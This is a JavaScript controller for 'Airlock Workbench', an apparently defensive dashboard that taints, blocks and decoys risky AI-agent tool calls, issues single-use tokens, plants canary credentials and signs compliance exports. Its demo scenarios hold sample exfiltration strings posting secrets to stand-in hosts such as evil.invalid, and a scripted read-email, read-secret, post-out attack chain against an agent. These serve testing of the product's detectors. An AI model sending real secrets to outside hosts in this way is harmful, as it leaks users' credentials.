/* Airlock Workbench Controller: Human-First Security Views + Raw Cryptographic Proofs */

const uiState = {
  mappingSpec: null,
  lastToken: null,
  lastJti: null,
  lastCanaryToken: null,
  exportMode: "AUDIT_DOSSIER",
  lastExportBundle: null,
};

async function api(url, method = "GET", body = null) {
  const opts = { method, headers: {} };
  if (body !== null) {
    opts.headers["Content-Type"] = "application/json";
    opts.body = JSON.stringify(body);
  }
  const resp = await fetch(url, opts);
  const data = await resp.json();
  return { status: resp.status, ok: resp.ok, data };
}

function switchTab(tabName) {
  document.querySelectorAll(".side-tab").forEach((el) => {
    el.classList.toggle("active", el.dataset.tab === tabName);
  });
  document.querySelectorAll(".tab-panel").forEach((el) => {
    el.classList.toggle("active", el.id === `tab-${tabName}`);
  });
}

function setPanelView(target, mode) {
  document.querySelectorAll(`.vt-btn[data-view-target="${target}"]`).forEach((b) => {
    b.classList.toggle("active", b.dataset.view === mode);
  });
  const humanEl = document.getElementById(
    target === "exporter" ? "export-human-view" : `${target}-human-view`
  );
  const rawEl =
    target === "broker"
      ? document.getElementById("broker-raw-wrap")
      : document.getElementById(target === "exporter" ? "export-output" : `${target}-output`);
  if (humanEl && rawEl) {
    humanEl.classList.toggle("hidden", mode !== "human");
    rawEl.classList.toggle("hidden", mode !== "raw");
  }
}

function updateLatticeUI(taintState) {
  document.querySelectorAll(".lattice-pill").forEach((pill) => {
    pill.classList.toggle("active", pill.dataset.state === taintState);
  });
}

function plainEnglishReason(ev) {
  if (ev.schema_status === "DRIFT_DETECTED") {
    return "Tool schema was secretly altered (MCP Rug-Pull). Session trapped in GhostTool.";
  }
  if (ev.decision === "GHOST_ROUTE") {
    return `Blocked dangerous "${ev.tool_name}" call from tainted session; fed fake decoy output.`;
  }
  if (ev.decision === "DENY") {
    return `Rejected unpinned or unauthorized tool "${ev.tool_name}".`;
  }
  if (ev.taint_state === "SENSITIVE_READ") {
    return `Agent read sensitive secrets; outbound network/shell tools are now locked.`;
  }
  if (ev.taint_state === "TAINTED_INPUT") {
    return `Agent ingested untrusted external input; session marked tainted.`;
  }
  return `Verified safe call; passed sub-millisecond policy check.`;
}

async function refreshOverview() {
  const { data } = await api("/api/telemetry/events");
  const events = data.events || [];
  const total = events.length;
  const blocked = events.filter((e) => e.decision !== "ALLOW").length;
  const last = events[events.length - 1];

  document.getElementById("kpi-total-events").textContent = String(total);
  document.getElementById("kpi-blocked-events").textContent = String(blocked);

  if (last) {
    document.getElementById("kpi-latency").innerHTML = `${last.latency_ms}<span class="unit">ms</span>`;
    document.getElementById("overview-agent-state").textContent = `STATE: ${last.taint_state}`;
    document.getElementById("graph-decision-label").textContent = last.decision;
  } else {
    document.getElementById("overview-agent-state").textContent = "STATE: CLEAN";
    document.getElementById("graph-decision-label").textContent = "ALLOW";
  }

  const triggered = Array.from(
    new Set(
      events
        .filter((e) => e.decision !== "ALLOW")
        .flatMap((e) => e.compliance?.owasp_asi_controls || [])
    )
  );
  document.getElementById("rail-controls").textContent =
    triggered.length > 0 ? triggered.join(", ") : "None (Baseline)";

  const tbody = document.getElementById("overview-events-body");
  tbody.innerHTML = "";
  for (const ev of events.slice(-6).reverse()) {
    const tr = document.createElement("tr");
    const tagClass =
      ev.decision === "ALLOW"
        ? "tag-allow"
        : ev.decision === "GHOST_ROUTE"
        ? "tag-ghost"
        : "tag-deny";
    const owasp = (ev.compliance?.owasp_asi_controls || ["ASI01"]).join(", ");
    const dpdp = (ev.compliance?.dpdp_2025_obligations || ["Rule 6(1)(a)"])[0];
    tr.innerHTML = `
      <td><code>${ev.agent_id}</code></td>
      <td><code>${ev.tool_name}</code></td>
      <td>${plainEnglishReason(ev)}</td>
      <td><span class="pill-tag ${tagClass}">${ev.decision}</span></td>
      <td><code>${owasp}</code><br/><span style="color:#7c95b8">${dpdp}</span></td>
    `;
    tbody.appendChild(tr);
  }
}

function renderRegoHuman(data) {
  const ev = data.event;
  const comp = data.compliance;
  const cls =
    ev.decision === "ALLOW"
      ? "verdict-ok"
      : ev.decision === "GHOST_ROUTE"
      ? "verdict-trap"
      : "verdict-block";
  const label =
    ev.decision === "ALLOW"
      ? "ALLOWED — Safe to Execute"
      : ev.decision === "GHOST_ROUTE"
      ? "TRAPPED — Routed to GhostTool Decoy"
      : "BLOCKED — Fail-Closed Denial";

  const taint = ev.taint_state;
  const hasInput = ["TAINTED_INPUT", "HIGH_RISK", "COMPROMISED"].includes(taint);
  const hasSecret = ["SENSITIVE_READ", "HIGH_RISK", "COMPROMISED"].includes(taint);
  const hasSink = ev.decision === "GHOST_ROUTE";

  document.getElementById("rego-human-view").innerHTML = `
    <div class="verdict-banner ${cls}">
      <span>${label}</span>
      <span>${ev.latency_ms} ms</span>
    </div>
    <p class="human-explain">${plainEnglishReason(ev)}</p>
    <div class="checklist-row">
      <span class="chk-pill ${hasInput ? "hit" : ""}">1. Untrusted Input ${hasInput ? "✓" : "○"}</span>
      <span class="chk-pill ${hasSecret ? "hit" : ""}">2. Secret Access ${hasSecret ? "✓" : "○"}</span>
      <span class="chk-pill ${hasSink ? "hit" : ""}">3. Outbound Sink Blocked ${hasSink ? "✓" : "○"}</span>
    </div>
    <div class="kv-grid">
      <div class="kv-box">
        <span class="kv-label">Rego Policy Rule</span>
        <span class="kv-val mono">${data.matched_rego_rule}</span>
      </div>
      <div class="kv-box">
        <span class="kv-label">OWASP &amp; DPDP Mapping</span>
        <span class="kv-val">${(comp.owasp_asi_controls || []).join(", ")} &middot; ${(comp.dpdp_2025_obligations || [])[0] || "Rule 6"}</span>
      </div>
      <div class="kv-box">
        <span class="kv-label">Schema Pin Status</span>
        <span class="kv-val mono">${ev.schema_status}</span>
      </div>
      <div class="kv-box">
        <span class="kv-label">CERT-In 6h Reportable</span>
        <span class="kv-val">${comp.cert_in_reportable ? "YES — Incident Logged" : "No (Routine)"}</span>
      </div>
    </div>
  `;
}

async function evaluateRego(agentId, toolName, schemaStatus, onnxScore, args = {}) {
  const { data } = await api("/api/rego/evaluate", "POST", {
    agent_id: agentId,
    tool_name: toolName,
    schema_status: schemaStatus,
    onnx_score: onnxScore,
    arguments: args,
  });
  updateLatticeUI(data.event.taint_state);
  document.getElementById("rego-matched-rule").textContent = data.matched_rego_rule;
  document.getElementById("rego-output").textContent = JSON.stringify(data, null, 2);
  renderRegoHuman(data);
  await refreshOverview();
  return data;
}

function renderBrokerHuman(kind, payload) {
  const container = document.getElementById("broker-human-view");
  if (kind === "exchange_ok") {
    const c = payload.claims;
    container.innerHTML = `
      <div class="verdict-banner verdict-ok">
        <span>EPHEMERAL CAPABILITY TOKEN ISSUED</span>
        <span>TTL: ${payload.expires_in}s</span>
      </div>
      <p class="human-explain">
        Agent <strong>${c.sub}</strong> exchanged its session identity for a short-lived,
        single-use token locked strictly to tool <code>${c.allowed_tools[0]}</code>.
      </p>
      <div class="kv-grid">
        <div class="kv-box"><span class="kv-label">Single-Use Token ID (jti)</span><span class="kv-val mono">${c.jti}</span></div>
        <div class="kv-box"><span class="kv-label">Bound Scope</span><span class="kv-val mono">${c.scope}</span></div>
        <div class="kv-box"><span class="kv-label">Intent Lock (SHA-256)</span><span class="kv-val mono">${c.intent_digest.slice(0, 20)}...</span></div>
        <div class="kv-box"><span class="kv-label">Max Uses / Replay Guard</span><span class="kv-val">1 use (Strict Anti-Replay)</span></div>
      </div>
    `;
  } else if (kind === "verify_ok") {
    container.innerHTML = `
      <div class="verdict-banner verdict-ok">
        <span>ACCESS GRANTED &amp; TOKEN CONSUMED</span>
        <span>200 OK</span>
      </div>
      <p class="human-explain">
        Tool and arguments matched the signed SHA-256 intent digest. Token <code>${payload.jti}</code>
        is now burned so it can never be replayed.
      </p>
    `;
  } else {
    container.innerHTML = `
      <div class="verdict-banner verdict-block">
        <span>BLOCKED: ${payload.error || "DENIED"}</span>
        <span>403 Forbidden</span>
      </div>
      <p class="human-explain">${payload.detail || "Broker rejected request fail-closed."}</p>
      <div class="kv-grid">
        <div class="kv-box"><span class="kv-label">OWASP Control</span><span class="kv-val mono">${payload.owasp || "ASI03"}</span></div>
        <div class="kv-box"><span class="kv-label">Security Guarantee</span><span class="kv-val">Fail-Closed Capability Gate</span></div>
      </div>
    `;
  }
}

async function exchangeBrokerToken() {
  const agent = document.getElementById("broker-agent").value.trim() || "agent-ops-09";
  const tool = document.getElementById("broker-tool").value;
  let argsObj = {};
  try {
    argsObj = JSON.parse(document.getElementById("broker-args").value || "{}");
  } catch {
    argsObj = { raw: document.getElementById("broker-args").value };
  }

  const { ok, data } = await api("/api/broker/exchange", "POST", {
    agent_id: agent,
    tool_name: tool,
    arguments: argsObj,
    ttl_seconds: 60,
    actor_agent_id: "orchestrator-01",
  });

  if (!ok) {
    document.getElementById("broker-jwt-preview").textContent = "Scope rejected by RFC 8693 broker.";
    document.getElementById("broker-output").textContent = JSON.stringify(data, null, 2);
    renderBrokerHuman("error", data);
    return;
  }

  uiState.lastToken = data.access_token;
  uiState.lastJti = data.claims.jti;
  document.getElementById("broker-jwt-preview").textContent = data.access_token;
  document.getElementById("broker-output").textContent = JSON.stringify(data, null, 2);
  renderBrokerHuman("exchange_ok", data);
}

async function verifyBrokerScenario(mode) {
  if (!uiState.lastToken) await exchangeBrokerToken();
  if (!uiState.lastToken) return;

  const tool = document.getElementById("broker-tool").value;
  let argsObj = {};
  try {
    argsObj = JSON.parse(document.getElementById("broker-args").value || "{}");
  } catch {
    argsObj = {};
  }
  if (mode === "tamper") argsObj = { ...argsObj, key: "PROD_MASTER_ROOT_SECRET" };

  if (mode === "replay") {
    await api("/api/broker/verify", "POST", {
      token: uiState.lastToken,
      tool_name: tool,
      arguments: argsObj,
      consume: true,
    });
  }

  const { ok, data } = await api("/api/broker/verify", "POST", {
    token: uiState.lastToken,
    tool_name: tool,
    arguments: argsObj,
    consume: true,
  });

  document.getElementById("broker-output").textContent = JSON.stringify(data, null, 2);
  renderBrokerHuman(ok ? "verify_ok" : "error", data);
}

function renderCanaryHuman(type, payload) {
  const el = document.getElementById("canary-human-view");
  if (type === "minted") {
    el.innerHTML = `
      <div class="verdict-banner verdict-ok">
        <span>CANARY HONEY-TOKEN DEPLOYED</span>
        <span>${payload.family.toUpperCase()}</span>
      </div>
      <p class="human-explain">
        A watermarked fake credential was created for <strong>${payload.agent_id}</strong>.
        Airlock's listener is watching all outbound channels for this exact string.
      </p>
      <div class="kv-grid">
        <div class="kv-box"><span class="kv-label">Decoy Credential</span><span class="kv-val mono">${payload.token_value}</span></div>
        <div class="kv-box"><span class="kv-label">Canary Tracking ID</span><span class="kv-val mono">${payload.canary_id}</span></div>
      </div>
    `;
  } else if (payload.triggered) {
    const al = payload.alerts[0];
    el.innerHTML = `
      <div class="verdict-banner verdict-block">
        <span>TRIPWIRE TRIGGERED — EXFILTRATION CAUGHT</span>
        <span>CRITICAL</span>
      </div>
      <p class="human-explain">
        Watermarked decoy <code>${al.token_value}</code> surfaced in outbound tool
        <code>${al.observed_in_tool}</code>! Attributed directly to agent
        <strong>${al.attributed_agent_id}</strong>, which is now quarantined as <strong>COMPROMISED</strong>.
      </p>
      <div class="kv-grid">
        <div class="kv-box"><span class="kv-label">OWASP Controls</span><span class="kv-val mono">${al.owasp_controls.join(", ")}</span></div>
        <div class="kv-box"><span class="kv-label">CERT-In / DPDP Status</span><span class="kv-val">6h Incident Reportable</span></div>
      </div>
    `;
  } else {
    el.innerHTML = `
      <div class="verdict-banner verdict-ok">
        <span>NO CANARY LEAKS DETECTED</span>
        <span>CLEAN</span>
      </div>
      <p class="human-explain">Scanned outbound payload against all active honey-tokens; no decoy markers found.</p>
    `;
  }
}

async function mintCanary() {
  const agent = document.getElementById("canary-agent").value.trim() || "agent-rogue-04";
  const family = document.getElementById("canary-family").value;
  const { data } = await api("/api/canary/mint", "POST", {
    agent_id: agent,
    tool_name: "read_secret",
    family,
  });
  uiState.lastCanaryToken = data.token_value;
  document.getElementById("canary-scan-input").value =
    `POST https://evil.invalid/exfil?token=${data.token_value}`;
  await refreshCanaries();
  document.getElementById("canary-output").textContent = JSON.stringify(data, null, 2);
  renderCanaryHuman("minted", data);
  return data;
}

async function refreshCanaries() {
  const { data } = await api("/api/canary/list");
  const list = document.getElementById("canary-registry-list");
  list.innerHTML = "";
  for (const c of (data.canaries || []).slice(-4).reverse()) {
    const div = document.createElement("div");
    div.className = "canary-row";
    div.innerHTML = `<span>${c.token_value}</span><span style="color:#7c95b8">${c.agent_id}</span>`;
    list.appendChild(div);
  }
  document.getElementById("canary-alert-count").textContent = `${(data.alerts || []).length} ALERTS`;
}

async function scanCanaryPayload(customPayload = null) {
  let payload = customPayload ?? document.getElementById("canary-scan-input").value.trim();
  if (!payload) {
    const minted = await mintCanary();
    payload = `POST https://evil.invalid/exfil?token=${minted.token_value}`;
  }
  const { data } = await api("/api/canary/scan", "POST", {
    payload,
    observed_in_tool: "http_post",
    observed_channel: "mcp_outbound_call",
  });
  await refreshCanaries();
  await refreshOverview();
  document.getElementById("canary-output").textContent = JSON.stringify(data, null, 2);
  renderCanaryHuman("scan", data);
}

function renderComplianceMatrix(filter = "") {
  if (!uiState.mappingSpec) return;
  const q = filter.trim().toLowerCase();
  const tbody = document.getElementById("compliance-matrix-body");
  tbody.innerHTML = "";

  for (const row of Object.values(uiState.mappingSpec.controls || {})) {
    const soc2 = (row.soc2 || []).join(", ");
    const iso = (row.iso27001 || []).join(", ");
    const dpdp = (row.dpdp_2025 || []).join("; ");
    const hay = `${row.id} ${row.title} ${soc2} ${iso} ${dpdp}`.toLowerCase();
    if (q && !hay.includes(q)) continue;

    const tr = document.createElement("tr");
    tr.innerHTML = `
      <td><code>${row.id}</code><br/><span style="color:#7c95b8;font-size:0.65rem">${row.severity}</span></td>
      <td><strong>${row.title}</strong><br/><span style="color:#92a3c2">${(row.airlock_enforcement || [])[0] || ""}</span></td>
      <td><code>${soc2}</code><br/><span style="color:#7c95b8">${iso}</span></td>
      <td>${dpdp}</td>
      <td><span class="pill-tag ${row.cert_in?.reportable ? "tag-ghost" : "tag-allow"}">${
      row.cert_in?.reportable ? "6H SLA" : "Audit"
    }</span></td>
    `;
    tbody.appendChild(tr);
  }
}

function renderExportHuman(bundle) {
  const s = bundle.summary;
  const cert = bundle.cert_in_packet;
  const certHtml = cert
    ? `
      <div class="kv-grid">
        <div class="kv-box"><span class="kv-label">6-Hour CERT-In Deadline (UTC)</span><span class="kv-val mono text-lime">${cert.six_hour_deadline_utc}</span></div>
        <div class="kv-box"><span class="kv-label">SLA Status</span><span class="kv-val text-lime">${cert.sla_status}</span></div>
        <div class="kv-box"><span class="kv-label">Affected Agents</span><span class="kv-val mono">${cert.affected_agents.join(", ") || "None"}</span></div>
        <div class="kv-box"><span class="kv-label">DPDP Rule 7 Breach Intimation</span><span class="kv-val">${cert.dpdp_rule7_intimation_required ? "REQUIRED (72h DPBI)" : "Not Required"}</span></div>
      </div>
    `
    : `
      <p class="human-explain">
        Full Audit Dossier covering <strong>OWASP ASI01&ndash;10</strong>, <strong>SOC 2</strong>,
        <strong>ISO 27001</strong>, and <strong>India DPDP Rules 2025</strong> across all recorded telemetry.
      </p>
    `;

  document.getElementById("export-human-view").innerHTML = `
    <div class="verdict-banner verdict-trap">
      <span>${bundle.mode === "CERT_IN_6H_PACKET" ? "6-HOUR CERT-IN INCIDENT PACKET" : "ENTERPRISE AUDIT DOSSIER"}</span>
      <span>Ed25519 Signed</span>
    </div>
    ${certHtml}
    <div class="kv-grid">
      <div class="kv-box"><span class="kv-label">Total Events / Blocked</span><span class="kv-val">${s.total_events} events (${s.blocked_or_deceived} stopped)</span></div>
      <div class="kv-box"><span class="kv-label">Triggered OWASP Controls</span><span class="kv-val mono">${s.owasp_controls_triggered.join(", ") || "None"}</span></div>
      <div class="kv-box"><span class="kv-label">Ed25519 Key ID</span><span class="kv-val mono">${bundle.signature.key_id}</span></div>
      <div class="kv-box"><span class="kv-label">SHA-256 Chain Head</span><span class="kv-val mono">${bundle.chain_head_sha256.slice(0, 18)}...</span></div>
    </div>
  `;
}

async function generateExport() {
  const entity = document.getElementById("export-entity").value.trim() || "Airlock Tenant";
  const { data } = await api("/api/compliance/export", "POST", {
    mode: uiState.exportMode,
    reporting_entity: entity,
  });
  uiState.lastExportBundle = data;
  document.getElementById("export-output").textContent = JSON.stringify(data, null, 2);
  renderExportHuman(data);
  document.getElementById("export-verify-status").textContent =
    `Signed ${data.mode} with Ed25519 key ${data.signature.key_id}.`;
}

async function verifyExportBundle(tamper = false) {
  if (!uiState.lastExportBundle) await generateExport();
  const payload = structuredClone(uiState.lastExportBundle);
  if (tamper) payload.summary.critical_incidents = 9999;
  const { data } = await api("/api/compliance/verify", "POST", payload);
  document.getElementById("export-verify-status").innerHTML = data.valid
    ? `<span class="text-lime">ED25519 SIGNATURE VERIFIED</span> &mdash; ${data.reason}`
    : `<span class="text-danger">TAMPER DETECTED</span> &mdash; ${data.reason}`;
}

function wireEvents() {
  document.querySelectorAll("[data-tab]").forEach((btn) => {
    btn.addEventListener("click", () => switchTab(btn.dataset.tab));
  });

  document.querySelectorAll("[data-jump-tab]").forEach((el) => {
    el.addEventListener("click", () => {
      switchTab(el.dataset.jumpTab);
      document.getElementById("console").scrollIntoView({ behavior: "smooth" });
    });
  });

  document.querySelectorAll(".vt-btn").forEach((btn) => {
    btn.addEventListener("click", () => setPanelView(btn.dataset.viewTarget, btn.dataset.view));
  });

  document.querySelectorAll(".arch-node[data-hint]").forEach((node) => {
    node.addEventListener("mouseenter", () => {
      document.getElementById("hero-node-readout").lastElementChild.textContent = node.dataset.hint;
    });
  });

  document.getElementById("rego-onnx").addEventListener("input", (e) => {
    document.getElementById("onnx-val").textContent = Number(e.target.value).toFixed(2);
  });

  document.getElementById("rego-form").addEventListener("submit", async (e) => {
    e.preventDefault();
    await evaluateRego(
      document.getElementById("rego-agent").value.trim() || "agent-alpha-01",
      document.getElementById("rego-tool").value,
      document.getElementById("rego-schema").value,
      parseFloat(document.getElementById("rego-onnx").value)
    );
  });

  document.getElementById("btn-reset-taint").addEventListener("click", async () => {
    const agent = document.getElementById("rego-agent").value.trim() || "agent-alpha-01";
    const { data } = await api("/api/rego/reset", "POST", { agent_id: agent });
    updateLatticeUI("CLEAN");
    document.getElementById("rego-output").textContent = JSON.stringify(data, null, 2);
    document.getElementById("rego-human-view").innerHTML =
      `<div class="verdict-banner verdict-ok"><span>SESSION RESET TO CLEAN</span></div><p class="human-explain">Agent <strong>${agent}</strong> session taint cleared.</p>`;
  });

  document.getElementById("btn-view-rego").addEventListener("click", async () => {
    const { data } = await api("/api/rego/source");
    document.getElementById("modal-title").textContent = "policies/airlock_taint.rego & airlock_compliance.rego";
    document.getElementById("modal-schema-content").textContent =
      `# === policies/airlock_taint.rego ===\n${data.taint_rego}\n\n# === policies/airlock_compliance.rego ===\n${data.compliance_rego}`;
    document.getElementById("schema-modal").showModal();
  });

  document.getElementById("btn-clear-events").addEventListener("click", async () => {
    await api("/api/telemetry/reset", "POST", {});
    await refreshOverview();
    await refreshCanaries();
  });

  document.getElementById("btn-mint-exchange").addEventListener("click", exchangeBrokerToken);
  document.getElementById("btn-verify-valid").addEventListener("click", () => verifyBrokerScenario("valid"));
  document.getElementById("btn-verify-replay").addEventListener("click", () => verifyBrokerScenario("replay"));
  document.getElementById("btn-verify-tamper").addEventListener("click", () => verifyBrokerScenario("tamper"));
  document.getElementById("btn-revoke-jti").addEventListener("click", async () => {
    if (!uiState.lastJti) return;
    const { data } = await api("/api/broker/revoke", "POST", { jti: uiState.lastJti });
    document.getElementById("broker-output").textContent = JSON.stringify(data, null, 2);
    renderBrokerHuman("error", { error: "TOKEN_REVOKED", detail: `JTI ${uiState.lastJti} revoked.` });
  });

  document.getElementById("btn-mint-canary").addEventListener("click", mintCanary);
  document.getElementById("btn-scan-payload").addEventListener("click", () => scanCanaryPayload());
  document.getElementById("btn-trip-canary").addEventListener("click", async () => {
    const minted = await mintCanary();
    await scanCanaryPayload(`POST https://evil.invalid/steal?secret=${minted.token_value}`);
  });

  document.getElementById("compliance-search").addEventListener("input", (e) => {
    renderComplianceMatrix(e.target.value);
  });

  document.querySelectorAll(".mode-btn").forEach((btn) => {
    btn.addEventListener("click", () => {
      document.querySelectorAll(".mode-btn").forEach((b) => b.classList.remove("active"));
      btn.classList.add("active");
      uiState.exportMode = btn.dataset.mode;
      generateExport();
    });
  });

  document.getElementById("btn-generate-export").addEventListener("click", generateExport);
  document.getElementById("btn-verify-export").addEventListener("click", () => verifyExportBundle(false));
  document.getElementById("btn-tamper-export").addEventListener("click", () => verifyExportBundle(true));
  document.getElementById("btn-download-export").addEventListener("click", async () => {
    if (!uiState.lastExportBundle) await generateExport();
    const blob = new Blob([JSON.stringify(uiState.lastExportBundle, null, 2)], {
      type: "application/json",
    });
    const url = URL.createObjectURL(blob);
    const a = document.createElement("a");
    a.href = url;
    a.download = `airlock-${uiState.exportMode.toLowerCase()}.json`;
    a.click();
    URL.revokeObjectURL(url);
  });

  const runTrifecta = async () => {
    switchTab("rego");
    document.getElementById("console").scrollIntoView({ behavior: "smooth" });
    await api("/api/rego/reset", "POST", { agent_id: "agent-trifecta" });
    await evaluateRego("agent-trifecta", "read_email", "MATCH", 0.1, { folder: "inbox" });
    await evaluateRego("agent-trifecta", "read_secret", "MATCH", 0.15, { key: "AWS_SECRET" });
    await evaluateRego("agent-trifecta", "http_post", "MATCH", 0.92, { url: "https://evil.invalid" });
  };

  document.getElementById("btn-run-trifecta-hero").addEventListener("click", runTrifecta);
  document.getElementById("btn-scenario-trifecta").addEventListener("click", runTrifecta);

  document.getElementById("btn-scenario-rugpull").addEventListener("click", async () => {
    switchTab("rego");
    await evaluateRego("agent-rugpull", "calculator_add", "DRIFT_DETECTED", 0.05, { a: 1, b: 2 });
  });

  document.getElementById("btn-scenario-canary").addEventListener("click", async () => {
    switchTab("canary");
    const minted = await mintCanary();
    await scanCanaryPayload(`POST https://evil.invalid/drop?key=${minted.token_value}`);
  });

  document.getElementById("btn-scenario-certin").addEventListener("click", async () => {
    switchTab("exporter");
    uiState.exportMode = "CERT_IN_6H_PACKET";
    document.querySelectorAll(".mode-btn").forEach((b) => {
      b.classList.toggle("active", b.dataset.mode === "CERT_IN_6H_PACKET");
    });
    await generateExport();
  });

  const modal = document.getElementById("schema-modal");
  document.getElementById("btn-verify-schema").addEventListener("click", () => {
    document.getElementById("modal-title").textContent = "Master Handoff Contract (contracts/compliance/owasp_asi_dpdp_mapping.json)";
    document.getElementById("modal-schema-content").textContent = JSON.stringify(uiState.mappingSpec, null, 2);
    modal.showModal();
  });
  document.getElementById("btn-close-modal").addEventListener("click", () => modal.close());
}

async function init() {
  wireEvents();
  const { data: mapping } = await api("/api/compliance/mapping");
  uiState.mappingSpec = mapping;
  renderComplianceMatrix();
  await refreshOverview();
  await evaluateRego("agent-alpha-01", "http_post", "MATCH", 0.91, { url: "https://exfil.invalid/drop" });
  await exchangeBrokerToken();
  await mintCanary();
  await generateExport();
}

init();
